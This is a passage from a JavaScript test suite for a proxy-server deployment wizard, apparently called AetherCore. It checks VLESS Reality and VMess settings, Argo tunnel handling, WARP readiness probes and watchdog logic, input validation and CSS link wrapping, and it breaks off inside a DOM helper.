const v208XrRealityFlow = AC.getProto('xr-vless-reality').fields.find(function(f) { return f.id === 'flow'; });
assert.deepStrictEqual(v208XrRealityFlow.options, ['xtls-rprx-vision'], 'XR Reality flow dropdown must offer only xtls-rprx-vision (no empty "none" option)');
assert.strictEqual(v208XrRealityFlow.default, 'xtls-rprx-vision', 'XR Reality flow default must be xtls-rprx-vision');
const v208SbRealityFlow = AC.getProto('sb-vless-reality').fields.find(function(f) { return f.id === 'flow'; });
assert.deepStrictEqual(v208SbRealityFlow.options, ['xtls-rprx-vision'], 'SB Reality flow dropdown must offer only xtls-rprx-vision (no empty "none" option)');
assert.strictEqual(v208SbRealityFlow.default, 'xtls-rprx-vision', 'SB Reality flow default must be xtls-rprx-vision');
const v208XhttpVision = AC.getProto('xr-xhttp-reality').fields.find(function(f) { return f.id === 'vision'; });
assert.deepStrictEqual(v208XhttpVision.options, ['', 'vision'], 'the XHTTP Vision档 toggle must keep its empty (off) option — it is not the Reality flow dropdown');
const v208FlowCfg = AC.ensureProtoDefaults(AC.getProto('xr-vless-reality'), { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6', flow: '' });
assert.strictEqual(v208FlowCfg.flow, 'xtls-rprx-vision', 'a stale empty flow must still default to xtls-rprx-vision');
const v208FlowState = AC.defaultState();
v208FlowState.serverIp = '203.0.113.10';
v208FlowState.selectedProtocols = ['xr-vless-reality', 'sb-vless-reality'];
v208FlowState.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6', flow: '' },
  'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6', flow: '' }
};
v208FlowState.features.cert.type = 'selfsign';
AC.state = v208FlowState;
const v208XrProto = AC.getProto('xr-vless-reality');
const v208SbProto = AC.getProto('sb-vless-reality');
assert.ok(v208XrProto.buildLink(v208FlowState.protoConfig['xr-vless-reality'], v208FlowState).includes('&flow=xtls-rprx-vision'), 'XR Reality link must carry flow=xtls-rprx-vision even from a stale empty flow');
assert.strictEqual(v208XrProto.buildClash(v208FlowState.protoConfig['xr-vless-reality'], v208FlowState).flow, 'xtls-rprx-vision', 'XR Reality Clash node must carry flow xtls-rprx-vision');
assert.strictEqual(v208XrProto.buildSingboxClient(v208FlowState.protoConfig['xr-vless-reality'], v208FlowState).flow, 'xtls-rprx-vision', 'XR Reality sing-box node must carry flow xtls-rprx-vision');
assert.strictEqual(v208XrProto.buildInbound(v208FlowState.protoConfig['xr-vless-reality'], v208FlowState).settings.clients[0].flow, 'xtls-rprx-vision', 'XR Reality inbound must carry flow xtls-rprx-vision');
assert.ok(v208SbProto.buildLink(v208FlowState.protoConfig['sb-vless-reality'], v208FlowState).includes('&flow=xtls-rprx-vision'), 'SB Reality link must carry flow=xtls-rprx-vision even from a stale empty flow');
assert.strictEqual(v208SbProto.buildClash(v208FlowState.protoConfig['sb-vless-reality'], v208FlowState).flow, 'xtls-rprx-vision', 'SB Reality Clash node must carry flow xtls-rprx-vision');
// VMess cards carry their fixed cipher; the client SNI of an Argo
// carrier is the Argo domain even when a card value is filled.
assert.strictEqual(AC.getProto('xr-vmess-ws').cipher, 'aes-128-gcm', 'XR-VMess-WS must declare its cipher aes-128-gcm');
assert.strictEqual(AC.getProto('sb-vmess-ws').cipher, 'auto', 'SB-VMess-WS must declare its cipher auto');
const v208ArgoState = AC.defaultState();
v208ArgoState.serverIp = '203.0.113.10';
v208ArgoState.selectedProtocols = ['xr-vmess-ws'];
v208ArgoState.protoConfig = { 'xr-vmess-ws': { port: 2053, uuid: AC.uuid(), path: '/vmws', sni: 'custom.example.com' } };
v208ArgoState.features.argo.enabled = true;
v208ArgoState.features.argo.type = 'temp';
v208ArgoState.features.argo.targetProto = 'xr-vmess-ws';
v208ArgoState.features.argo.port = 2053;
v208ArgoState.features.cert.type = 'selfsign';
assert.strictEqual(AC.clientSniFor(AC.getProto('xr-vmess-ws'), v208ArgoState.protoConfig['xr-vmess-ws'], v208ArgoState), '__ARGO_DOMAIN__', 'a temp Argo carrier must use the Argo domain as its client SNI, not the card value');
v208ArgoState.features.argo.type = 'fixed';
v208ArgoState.features.argo.domain = 'fixed.example.com';
assert.strictEqual(AC.clientSniFor(AC.getProto('xr-vmess-ws'), v208ArgoState.protoConfig['xr-vmess-ws'], v208ArgoState), 'fixed.example.com', 'a fixed Argo carrier must use its fixed domain as its client SNI');
v208ArgoState.features.argo.enabled = false;
assert.strictEqual(AC.clientSniFor(AC.getProto('xr-vmess-ws'), v208ArgoState.protoConfig['xr-vmess-ws'], v208ArgoState), 'custom.example.com', 'a direct VMess node must use the card SNI value');
// Step-4 card summary must be a pure function refreshed in place;
// the cipher note and the disabled SNI must be in the card renderer.
const v208UiSrc = fs.readFileSync(path.join(JS_DIR, 'ui.js'), 'utf8');
assert.ok(v208UiSrc.includes('function connLineFor(p, cfg, st)'), 'the card bottom summary must be a pure connLineFor helper');
assert.ok(v208UiSrc.includes('function refreshCardSummary(pid, cardEl)'), 'the card bottom summary refresh must be a shared refreshCardSummary helper');
assert.ok(v208UiSrc.includes('refreshCardSummary(protoId,'), 'editing a Step-4 field must refresh that card summary in place');
assert.ok(v208UiSrc.includes('refreshCardSummary(pid,'), 'the rand-port button must refresh that card summary in place');
assert.ok(v208UiSrc.includes("if (p.cipher) extraNotes.push('加密方式：' + p.cipher)"), 'VMess cards must show their cipher in the notes');
assert.ok(v208UiSrc.includes('sniDisabled'), 'the SNI input must be disabled for an Argo carrier');
assert.ok(v208UiSrc.includes('SNI 使用 Argo 隧道域名'), 'the card must explain that a carrier uses the Argo domain as SNI');
// Switching Argo from fixed back to temp must clear the fixed pair.
const v208TempArgo = AC.defaultState();
v208TempArgo.features.argo.enabled = true;
v208TempArgo.features.argo.type = 'temp';
v208TempArgo.features.argo.domain = 'old.example.com';
v208TempArgo.features.argo.token = 'eyJhbGciOiJIUzI1NiJ9.eyJhY2NvdW50X2lkIjoiMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAifQ.test';
AC.clearArgoFixedIfTemp(v208TempArgo);
assert.strictEqual(v208TempArgo.features.argo.domain, '', 'a temp Argo tunnel must not keep a stale fixed domain');
assert.strictEqual(v208TempArgo.features.argo.token, '', 'a temp Argo tunnel must not keep a stale fixed token');
const v208FixedToken = 'eyJhbGciOiJIUzI1NiJ9.eyJhY2NvdW50X2lkIjoiMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAwMDAifQ.test';
const v208FixedArgo = AC.defaultState();
v208FixedArgo.features.argo.enabled = true;
v208FixedArgo.features.argo.type = 'fixed';
v208FixedArgo.features.argo.domain = 'fixed.example.com';
v208FixedArgo.features.argo.token = v208FixedToken;
AC.clearArgoFixedIfTemp(v208FixedArgo);
assert.strictEqual(v208FixedArgo.features.argo.domain, 'fixed.example.com', 'a fixed Argo tunnel must keep its domain');
assert.strictEqual(v208FixedArgo.features.argo.token, v208FixedToken, 'a fixed Argo tunnel must keep its token');
const v208StateSrc = fs.readFileSync(path.join(JS_DIR, 'state.js'), 'utf8');
assert.ok(v208StateSrc.includes('AC.clearArgoFixedIfTemp(s);'), 'readState must clear a stale fixed pair when the type is not fixed');
const v208AppSrc = fs.readFileSync(path.join(JS_DIR, 'app.js'), 'utf8');
assert.ok(v208AppSrc.includes("document.getElementById('f-argo-domain')") && v208AppSrc.includes("dEl.value = '';"), 'switching Argo to temp must clear the fixed domain field');
assert.ok(v208AppSrc.includes("document.getElementById('f-argo-token')") && v208AppSrc.includes("tEl.value = '';"), 'switching Argo to temp must clear the fixed token field');
// After the readState-equivalent clearing, the generated state.json
// must not carry the stale fixed pair.
const v208GenState = AC.defaultState();
v208GenState.serverIp = '203.0.113.10';
v208GenState.selectedProtocols = ['xr-vmess-ws'];
v208GenState.protoConfig = { 'xr-vmess-ws': { port: 2053, uuid: AC.uuid(), path: '/vmws', sni: '' } };
v208GenState.features.argo.enabled = true;
v208GenState.features.argo.type = 'temp';
v208GenState.features.argo.domain = 'old.example.com';
v208GenState.features.argo.token = 'old-token';
v208GenState.features.cert.type = 'selfsign';
AC.clearArgoFixedIfTemp(v208GenState);
AC.state = v208GenState;
const v208Script = AC.generators.bash.generate(AC.state);
assert.ok(!v208Script.includes('old.example.com'), 'the generated state.json must not carry a stale fixed Argo domain after switching to temp');
assert.ok(!v208Script.includes('old-token'), 'the generated state.json must not carry a stale fixed Argo token after switching to temp');
const v208Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(v208Index.includes('?v=1.5.37'), 'wizard cache stamp must be ?v=1.5.37');
assert.ok(!v208Index.includes('?v=1.5.23'), 'no stale ?v=1.5.23 reference may remain');
assert.ok(v203Unreleased.includes('VLESS Reality 流控下拉框去掉“无”，Vision 写死 (v20.8)'), 'Unreleased section must record the v20.8 flow item');
assert.ok(v203Unreleased.includes('第 4 步卡片底部摘要改端口后立即更新 (v20.8)'), 'Unreleased section must record the v20.8 summary item');
assert.ok(v203Unreleased.includes('VMess 卡片显示加密方式，Argo 承载时 SNI 框禁用 (v20.8)'), 'Unreleased section must record the v20.8 VMess item');
assert.ok(v203Unreleased.includes('切 Argo 回临时隧道时固定域名/Token 不再残留 (v20.8)'), 'Unreleased section must record the v20.8 Argo item');

// §50 (v20.9): comprehensive VPS test of v20.7 — two findings.
// (1) `aether warp` hot-switch always failed: _atomic_json_temp made
// a validation temp file with no .json extension and xray run -test
// determines the config format from the extension (exit 23). The temp
// file must end in .json. (2) The WARP WireGuard endpoint sometimes
// did not come up after a deploy: start_service only waits for
// systemctl is-active (process running), never for the first
// WireGuard handshake to complete, and the deploy script never
// verified the WARP exit. The deploy must now probe each WARP SOCKS
// endpoint after the cores start, retry, restart the core once on a
// persistent failure, and only warn (never fail the deploy).
const v209CfgSrc = fs.readFileSync(path.join(ROOT, 'server/apply_cfg.py'), 'utf8');
assert.ok(v209CfgSrc.includes('tempfile.mkstemp(prefix=".warp-check-", suffix=".json"'), 'the WARP validation temp file must carry a .json suffix so xray run -test can determine its format');
const v209WarpState = AC.defaultState();
v209WarpState.serverIp = '203.0.113.10';
v209WarpState.selectedProtocols = ['xr-vless-reality', 'sb-vless-reality'];
v209WarpState.protoConfig = {
  'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' },
  'sb-vless-reality': { port: 1443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' }
};
v209WarpState.features.warp.enabled = true;
v209WarpState.features.warp.mode = 'selective';
v209WarpState.features.warp.apps = ['openai'];
v209WarpState.features.cert.type = 'selfsign';
AC.state = v209WarpState;
const v209WarpSh = AC.generators.bash.generate(AC.state);
assert.ok(v209WarpSh.includes('wait_warp_ready() {'), 'the deploy script must define the WARP readiness helper');
assert.ok(v209WarpSh.includes('wait_warp_ready 40001 ac-xray'), 'the deploy script must probe the Xray WARP endpoint (40001) after starting the cores');
assert.ok(v209WarpSh.includes('wait_warp_ready 40000 ac-singbox'), 'the deploy script must probe the sing-box WARP endpoint (40000) after starting the cores');
assert.ok(v209WarpSh.indexOf('wait_warp_ready 40001 ac-xray') > v209WarpSh.indexOf('start_service ac-xray'), 'the Xray WARP probe must run after the Xray service starts');
assert.ok(v209WarpSh.indexOf('wait_warp_ready 40000 ac-singbox') > v209WarpSh.indexOf('start_service ac-singbox'), 'the sing-box WARP probe must run after the sing-box service starts');
assert.ok(v209WarpSh.indexOf('wait_warp_ready 40001 ac-xray') < v209WarpSh.indexOf('log_step "AetherCore 部署完成"'), 'the WARP probes must run before the deploy reports completion');
assert.ok(v209WarpSh.includes('*warp=on*'), 'the readiness probe must judge the WARP exit by warp=on in the trace output');
assert.ok(v209WarpSh.includes('log_warn "WARP 探针 ${port} 60 秒未通，重启 ${svc} 后重试"'), 'a persistently failing WARP probe must restart the core and retry');
assert.ok(v209WarpSh.includes('Watchdog 将继续尝试恢复"\n  return 0'), 'the WARP readiness helper must return 0 even when the probe never succeeds (never fail the deploy)');
lintBashScript(v209WarpSh, 'v209-warp-ready');
const v209NoWarpState = AC.defaultState();
v209NoWarpState.serverIp = '203.0.113.10';
v209NoWarpState.selectedProtocols = ['xr-vless-reality'];
v209NoWarpState.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'a1b2c3d4e5f6' } };
v209NoWarpState.features.warp.enabled = false;
v209NoWarpState.features.cert.type = 'selfsign';
AC.state = v209NoWarpState;
const v209NoWarpSh = AC.generators.bash.generate(AC.state);
assert.ok(!v209NoWarpSh.includes('wait_warp_ready 40001'), 'a deployment with WARP off must not probe the Xray WARP endpoint');
assert.ok(!v209NoWarpSh.includes('wait_warp_ready 40000'), 'a deployment with WARP off must not probe the sing-box WARP endpoint');
const v209Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
assert.ok(v209Index.includes('?v=1.5.37'), 'wizard cache stamp must be ?v=1.5.37');
assert.ok(!v209Index.includes('?v=1.5.24'), 'no stale ?v=1.5.24 reference may remain');
assert.ok(v203Unreleased.includes('aether warp 热切换不再因校验临时文件缺 .json 后缀失败 (v20.9)'), 'Unreleased section must record the v20.9 warp-switch item');
assert.ok(v203Unreleased.includes('部署完先验 WARP 出口再报完成 (v20.9)'), 'Unreleased section must record the v20.9 WARP-readiness item');

// §51 (v20.10): F1 follow-up after the v20.8/v20.9 VPS test — T7 #1 showed
// wait_warp_ready restarting after 30s can interrupt a WireGuard handshake
// that would have completed on its own retry (backoff up to ~2 min; the
// journal showed repeated `context canceled`). Probe a full 60s per round
// and restart at most twice. The watchdog used to probe one port and
// restart both cores; it now probes both ports and restarts only the
// failing core. `aether warp` hot-switch now also verifies the exit.
const v210WarpFn = v209WarpSh.slice(v209WarpSh.indexOf('wait_warp_ready() {'), v209WarpSh.indexOf('log_warn "WARP 探针 ${port} 仍未通'));
assert.ok(v210WarpFn.includes('for attempt in 1 2 3'), 'the readiness helper must run three probe rounds');
assert.ok(v210WarpFn.includes('for _ in 1 2 3 4 5 6 7 8 9 10 11 12'), 'each readiness round must probe 12 times (60 seconds) before restarting the core');
assert.strictEqual((v210WarpFn.match(/systemctl restart "\$svc"/g) || []).length, 1, 'the readiness helper must hold a single restart statement, executed at most twice (rounds 1 and 2)');
assert.ok(v209WarpSh.includes('FAIL_SB=0; FAIL_XR=0; LAST_SB=0; LAST_XR=0'), 'the watchdog must track failures per WARP port');
assert.ok(v209WarpSh.includes('x "socks5h://127.0.0.1:40000"'), 'the watchdog must probe the sing-box WARP port (40000)');
assert.ok(v209WarpSh.includes('x "socks5h://127.0.0.1:40001"'), 'the watchdog must probe the Xray WARP port (40001)');
assert.ok(v209WarpSh.includes('systemctl restart ac-singbox 2>/dev/null || true; FAIL_SB=0'), 'the watchdog must restart only the sing-box core when its port fails');
assert.ok(v209WarpSh.includes('systemctl restart ac-xray 2>/dev/null || true; FAIL_XR=0'), 'the watchdog must restart only the Xray core when its port fails');
assert.ok(!v209WarpSh.includes('systemctl restart ac-singbox ac-xray'), 'the watchdog must never restart both cores together');
lintBashScript(v209WarpSh, 'v210-watchdog');
assert.ok(v209CfgSrc.includes('def _probe_warp_ready(port: int, timeout: int = 25) -> bool:'), 'v20.12: the hot-switch probe now runs 25-second rounds (was 60)');
// v20.12: the hot switch no longer only warns after one 60s probe — it
// restarts the core, retries 25s, then re-registers an independent
// credential for that core before warning (see §55).
assert.ok(v209CfgSrc.includes('if _probe_warp_ready(port, timeout=25):'), 'v20.12: the hot switch must probe each WARP port in 25-second rounds');
assert.ok(v203Unreleased.includes('WARP 就绪检查先探满 60 秒再重启，最多重启两次 (v20.10)'), 'Unreleased section must record the v20.10 readiness item');
assert.ok(v203Unreleased.includes('看门狗分核探两个端口、只重启坏核；热切换后也验出口 (v20.10)'), 'Unreleased section must record the v20.10 watchdog item');
assert.ok(!v209Index.includes('?v=1.5.25'), 'no stale ?v=1.5.25 reference may remain');

// §52 (v20.11): Gemini re-review of v20.10 — five UI fixes.
// (1) Step-4 "随机" port button must refresh the card summary.
// (2) XHTTP with TLS mode 'none' must not show an SNI.
// (3) AC_PROTOS import without AC_ARGO must not leave Argo on with no carrier.
// (4) Step-1 invalid inputs get a red border + aria-invalid; acme without a
// domain blocks 1 -> 2. (5) Search empty state, WARP app matrix collapse
// under global modes, subscription links wrap at natural points.
const v2011UiSrc = fs.readFileSync(path.join(ROOT, 'web/js/ui.js'), 'utf8');
const v2011AppSrc = fs.readFileSync(path.join(ROOT, 'web/js/app.js'), 'utf8');
const v2011Index = fs.readFileSync(path.join(ROOT, 'web/index.html'), 'utf8');
const v2011Css = fs.readFileSync(path.join(ROOT, 'web/css/components.css'), 'utf8');

// (1) Step-4 "随机" port button must refresh the card summary.
// Covered by the faithful-DOM test in §53 (real rand-port click
// against cards built by renderConfigPanels); the old source-only
// assertions are deleted, they never invoked the handler.

// (2) Rendered for real through UI.renderConfigPanels on the stub DOM
// (same renderStep4 helper as §18): an XHTTP node with TLS mode 'none'
// carries no SNI, while 'tls' still shows it.
const v2011XhttpNone = AC.defaultState();
Object.assign(v2011XhttpNone, { serverIp: '192.3.247.22', domain: 'example.com' });
v2011XhttpNone.selectedProtocols = ['xr-xhttp-tls'];
v2011XhttpNone.protoConfig = { 'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'none', sni: 'example.com', vision: '' } };
const v2011XhttpNoneHtml = renderStep4(v2011XhttpNone);
assert.ok(!v2011XhttpNoneHtml.includes('SNI：'), 'an XHTTP card with TLS mode none must show no SNI item');
const v2011XhttpTls = AC.defaultState();
Object.assign(v2011XhttpTls, { serverIp: '192.3.247.22', domain: 'example.com' });
v2011XhttpTls.selectedProtocols = ['xr-xhttp-tls'];
v2011XhttpTls.protoConfig = { 'xr-xhttp-tls': { port: 8444, uuid: AC.uuid(), path: '/xhttp', mode: 'auto', security: 'tls', sni: 'example.com', vision: '' } };
const v2011XhttpTlsHtml = renderStep4(v2011XhttpTls);
assert.ok(v2011XhttpTlsHtml.includes('SNI：example.com'), 'an XHTTP card with TLS mode tls must still show the SNI');

// (3) Argo on + a plain AC_PROTOS whose list has no carrier must turn
// Argo off; a list that keeps a carrier keeps it on; temp excludes
// argoFixedOnly carriers; an explicit AC_ARGO=off still turns it off.
const v2011ArgoOff = AC.defaultState();
v2011ArgoOff.features.argo.enabled = true;
v2011ArgoOff.features.argo.type = 'temp';
v2011ArgoOff.selectedProtocols = ['sb-vmess-ws'];
v2011ArgoOff.protoConfig = { 'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/vmws', sni: '' } };
AC.state = v2011ArgoOff;
const v2011ImpNoCarrier = AC.generators.cmdline.importCommand('AC_PROTOS="xr-vless-reality:443,sb-hysteria2:8443"');
assert.ok(v2011ImpNoCarrier.ok, 'AC_PROTOS import without AC_ARGO must still succeed');
assert.equal(AC.state.features.argo.enabled, false, 'importing a protocol list with no Argo carrier must turn Argo off instead of leaving it on with no carrier');
const v2011ArgoKeep = AC.defaultState();
v2011ArgoKeep.features.argo.enabled = true;
v2011ArgoKeep.features.argo.type = 'temp';
v2011ArgoKeep.selectedProtocols = ['sb-vmess-ws'];
v2011ArgoKeep.protoConfig = { 'sb-vmess-ws': { port: 8880, uuid: AC.uuid(), path: '/vmws', sni: '' } };
AC.state = v2011ArgoKeep;
const v2011ImpCarrier = AC.generators.cmdline.importCommand('AC_PROTOS="sb-vmess-ws:8880,xr-vless-reality:443"');
assert.ok(v2011ImpCarrier.ok, 'AC_PROTOS import with a carrier must still succeed');
assert.equal(AC.state.features.argo.enabled, true, 'importing a protocol list that keeps an Argo carrier must keep Argo on');
const v2011ArgoFixedOnly = AC.defaultState();
v2011ArgoFixedOnly.features.argo.enabled = true;
v2011ArgoFixedOnly.features.argo.type = 'temp';
v2011ArgoFixedOnly.selectedProtocols = ['sb-vmess-ws'];
AC.state = v2011ArgoFixedOnly;
const v2011ImpFixedOnly = AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:8444"');
assert.ok(v2011ImpFixedOnly.ok, 'AC_PROTOS import with only a fixed-only carrier must still succeed');
assert.equal(AC.state.features.argo.enabled, false, 'a temp Argo with only a fixed-only carrier in the new list must turn Argo off');
const v2011ArgoFixed = AC.defaultState();
v2011ArgoFixed.features.argo.enabled = true;
v2011ArgoFixed.features.argo.type = 'fixed';
v2011ArgoFixed.selectedProtocols = ['sb-vmess-ws'];
AC.state = v2011ArgoFixed;
const v2011ImpFixed = AC.generators.cmdline.importCommand('AC_PROTOS="xr-xhttp-tls:8444"');
assert.ok(v2011ImpFixed.ok, 'AC_PROTOS import with a fixed-only carrier must still succeed');
assert.equal(AC.state.features.argo.enabled, true, 'a fixed Argo with a fixed-only carrier in the new list must keep Argo on');
const v2011ArgoExplicitOff = AC.defaultState();
v2011ArgoExplicitOff.features.argo.enabled = true;
v2011ArgoExplicitOff.features.argo.type = 'temp';
v2011ArgoExplicitOff.selectedProtocols = ['sb-vmess-ws'];
AC.state = v2011ArgoExplicitOff;
const v2011ImpOff = AC.generators.cmdline.importCommand('AC_PROTOS="sb-vmess-ws:8880" AC_ARGO="off"');
assert.ok(v2011ImpOff.ok, 'AC_PROTOS import with AC_ARGO=off must still succeed');
assert.equal(AC.state.features.argo.enabled, false, 'an explicit AC_ARGO=off must still turn Argo off');

// (4) acme without a domain is a Step-1 error: it blocks 1 -> 2 (the
// Wizard.go gate reads step1Errors), marks the domain field, and still
// blocks Step 5 (it stays in `errors`). Field-level errors map to
// their inputs so the UI can mark them invalid.
const v2011Acme = AC.defaultState();
v2011Acme.features.cert.type = 'acme';
v2011Acme.domain = '';
v2011Acme.selectedProtocols = ['xr-vless-reality'];
v2011Acme.protoConfig = { 'xr-vless-reality': { port: 443, uuid: AC.uuid(), dest: 'www.apple.com:443', sni: 'www.apple.com', shortId: 'abcd1234' } };
const v2011AcmeDiag = AC.validate(v2011Acme);
assert.ok(v2011AcmeDiag.step1Errors.some(function(e) { return e.indexOf('acme.sh') >= 0; }), 'acme without a domain must be a Step-1 error that blocks 1 -> 2');
assert.ok(v2011AcmeDiag.errors.some(function(e) { return e.indexOf('acme.sh') >= 0; }), 'acme without a domain must still block Step 5');
assert.ok(v2011AcmeDiag.step1FieldErrors.domain !== undefined, 'acme without a domain must mark the domain field invalid');
const v2011AcmeNoProto = AC.defaultState();
v2011AcmeNoProto.features.cert.type = 'acme';
v2011AcmeNoProto.domain = '';
const v2011AcmeNoProtoDiag = AC.validate(v2011AcmeNoProto);
assert.ok(v2011AcmeNoProtoDiag.step1Errors.some(function(e) { return e.indexOf('acme.sh') >= 0; }), 'acme without a domain must block 1 -> 2 even before any protocol is picked');
v2011Acme.domain = 'example.com';
const v2011AcmeOkDiag = AC.validate(v2011Acme);
assert.ok(!v2011AcmeOkDiag.step1Errors.some(function(e) { return e.indexOf('acme.sh') >= 0; }), 'acme with a domain filled in must not raise the domain error');
assert.ok(!v2011AcmeOkDiag.step1FieldErrors.domain, 'acme with a domain filled in must clear the domain field error');
const v2011BadIp = AC.defaultState();
v2011BadIp.serverIp = '999.1.1.1';
v2011BadIp.selectedProtocols = ['xr-vless-reality'];
assert.ok(AC.validate(v2011BadIp).step1FieldErrors.serverIp !== undefined, 'an invalid VPS IP must map to the serverIp field');
v2011BadIp.serverIp = '192.3.247.22';
assert.ok(!AC.validate(v2011BadIp).step1FieldErrors.serverIp, 'a valid VPS IP must clear the serverIp field error');
const v2011BadCdn = AC.defaultState();
v2011BadCdn.cdnIp = 'not an ip or host!!';
v2011BadCdn.selectedProtocols = ['xr-vless-reality'];
assert.ok(AC.validate(v2011BadCdn).step1FieldErrors.cdnIp !== undefined, 'an invalid preferred IP must map to the cdnIp field');
assert.ok(v2011AppSrc.includes('markStep1Invalid'), 'app.js must mark Step-1 inputs invalid from the validator field map');
assert.ok(v2011AppSrc.includes('aria-invalid'), 'app.js must set aria-invalid on invalid Step-1 inputs');
assert.ok(v2011Css.includes('.input.invalid'), 'the stylesheet must define a red-border style for invalid inputs');

// (5a) Protocol search with no matches shows an empty state; a search
// that matches cards does not. Covered by the faithful-DOM test in
// §53 (real input events on #proto-search); the old stub helper only
// exercised the removed append-to-grid implementation.

// (5b) The 11-app matrix collapses under the global / dual-stack WARP
// modes and stays visible for selective and custom. Covered by the
// faithful-DOM test in §53 (real radio change events); the old stub
// test only called syncWarpAppMatrix with a fake field and never
// exercised the wiring. The wiring assertions stay: the field must
// carry the id, and a Step-3 change must re-sync it.
assert.ok(v2011Index.includes('id="warp-apps-field"'), 'the app matrix field must carry an id for the collapse toggle');
assert.ok(v2011AppSrc.includes('UI.syncWarpAppMatrix()'), 'changing a Step-3 field must re-sync the app matrix visibility');

// (5c) Subscription links must break at natural points, not mid-extension.
const v2011AggRule = /\.agg-v \{[^}]*\}/.exec(v2011Css);
assert.ok(v2011AggRule, 'the .agg-v rule must exist');
assert.ok(v2011AggRule[0].includes('overflow-wrap: anywhere'), 'subscription links must wrap at natural points (overflow-wrap: anywhere)');
assert.ok(!v2011AggRule[0].includes('word-break: break-all'), 'subscription links must not break mid-extension (no break-all on .agg-v)');

// (5d) Step-5 node links get the same wrapping fix: .node-uri must
// never split a token mid-word (no break-all) and must NOT use
// overflow-wrap: anywhere — live, anywhere still let the browser cut
// a long URL wherever the line ended instead of breaking early at
// the <wbr> before the token (the XHTTP link split "%2Fxhttp" into
// "%2Fx"|"http"). Breaks now come only from the <wbr>s the renderer
// inserts (after each / & ? = and inside segments longer than 16
// chars), so .node-uri uses overflow-wrap: normal; the <wbr>
// placement is asserted behaviourally in §54. .agg-v keeps
// anywhere (its short aggregate links passed live and must not change).
const v2011NodeRule = /\.node-uri \{[^}]*\}/.exec(v2011Css);
assert.ok(v2011NodeRule, 'the .node-uri rule must exist');
assert.ok(v2011NodeRule[0].includes('overflow-wrap: normal'), 'node links must only break at <wbr> (overflow-wrap: normal, not anywhere)');
assert.ok(!v2011NodeRule[0].includes('overflow-wrap: anywhere'), 'node links must not use overflow-wrap: anywhere (it breaks mid-token to fill the line)');
assert.ok(!v2011NodeRule[0].includes('word-break: break-all'), 'node links must not break mid-word (no break-all on .node-uri)');
assert.ok(v2011NodeRule[0].includes('word-break: normal'), 'node links must use word-break: normal like .agg-v');

// (bookkeeping) Changelog records the batch; no stale stamp remains.
assert.ok(v203Unreleased.includes('第 4 步“随机”端口按钮也刷新卡片底部摘要 (v20.11)'), 'Unreleased section must record the v20.11 rand-port item');
assert.ok(v203Unreleased.includes("XHTTP 的 TLS 模式选 none 时卡片不再显示 SNI (v20.11)"), 'Unreleased section must record the v20.11 XHTTP SNI item');
assert.ok(v203Unreleased.includes('AC_PROTOS 导入不再把 Argo 留在无承载状态 (v20.11)'), 'Unreleased section must record the v20.11 Argo import item');
assert.ok(v203Unreleased.includes('第 1 步输入框标红 + acme 没填域名拦在第 1 步 (v20.11)'), 'Unreleased section must record the v20.11 step-1 validation item');
assert.ok(v203Unreleased.includes('三处小打磨：搜索无结果空态、全局 WARP 收起应用矩阵、订阅链接不断扩展名 (v20.11)'), 'Unreleased section must record the v20.11 polish item');
assert.ok(v203Unreleased.includes('第 4 步卡片摘要改走稳定 id、搜索空态独立成元素、全局 WARP 按实际选中模式收矩阵 (v20.11-fix)'), 'Unreleased section must record the v20.11-fix hardening item');
assert.ok(v203Unreleased.includes('第 5 步节点链接也不从词中断开 (v20.11-fix)'), 'Unreleased section must record the v20.11-fix node-uri item');
assert.ok(v203Unreleased.includes('第 5 步节点链接只在 / & ? = 处断行 (v20.11-fix2)'), 'Unreleased section must record the v20.11-fix2 node-link wbr item');
assert.ok(v203Unreleased.includes('第 5 步节点链接长段按 16 字符切块、只在 <wbr> 处断行 (v20.11-fix3)'), 'Unreleased section must record the v20.11-fix3 node-link chunk item');
assert.ok(v2011Index.includes('?v=1.5.37'), 'the cache stamp must be ?v=1.5.37 after the v20.11-fix3 change');


// ---- Faithful DOM (for §53) ----
// The old fakeEl/fakeDocument stub could not exercise handlers: its
// querySelectorAll always returned [], and innerHTML was a dead string,
// so renderConfigPanels built cards whose buttons never became real
// elements and no handler was ever invoked. This DOM parses real
// innerHTML into real element trees (querySelector/querySelectorAll,
// closest, classList, addEventListener/dispatchEvent, radio groups,
// select values) and boots the real page (index.html + all scripts in
// page order) in a vm context, so §53 clicks and types for real.
// Faithful minimal DOM for reproducing the AetherCore wizard in Node.
// Built for diagnosis + the verify.mjs harness: parses real innerHTML
// into real element trees (unlike the old fakeEl stub, whose
// querySelectorAll always returned [] and whose innerHTML was a dead
// string, so no handler was ever really exercised).


const VOID_TAGS = new Set(['input', 'br', 'img', 'hr', 'meta', 'link', 'area', 'base', 'col', 'embed', 'source', 'track', 'wbr']);

function decodeEntities(s) {
  return String(s).replace(/&(#x[0-9a-fA-F]+|#\d+|[a-zA-Z]+);/g, (m, e) => {
    if (e[0] === '#') {
      const cp = e[1] === 'x' ? parseInt(e.slice(2), 16) : parseInt(e.slice(1), 10);
      return Number.isNaN(cp) ? m : String.fromCodePoint(cp);
    }
    switch (e) {
      case 'amp': return '&'; case 'lt': return '<'; case 'gt': return '>';
      case 'quot': return '"'; case 'apos': case '#39': return "'";
      case 'nbsp': return '\u00a0'; case 'times': return '\u00d7';
      default: return m;
    }
  });
}
function escapeHtml(s) {
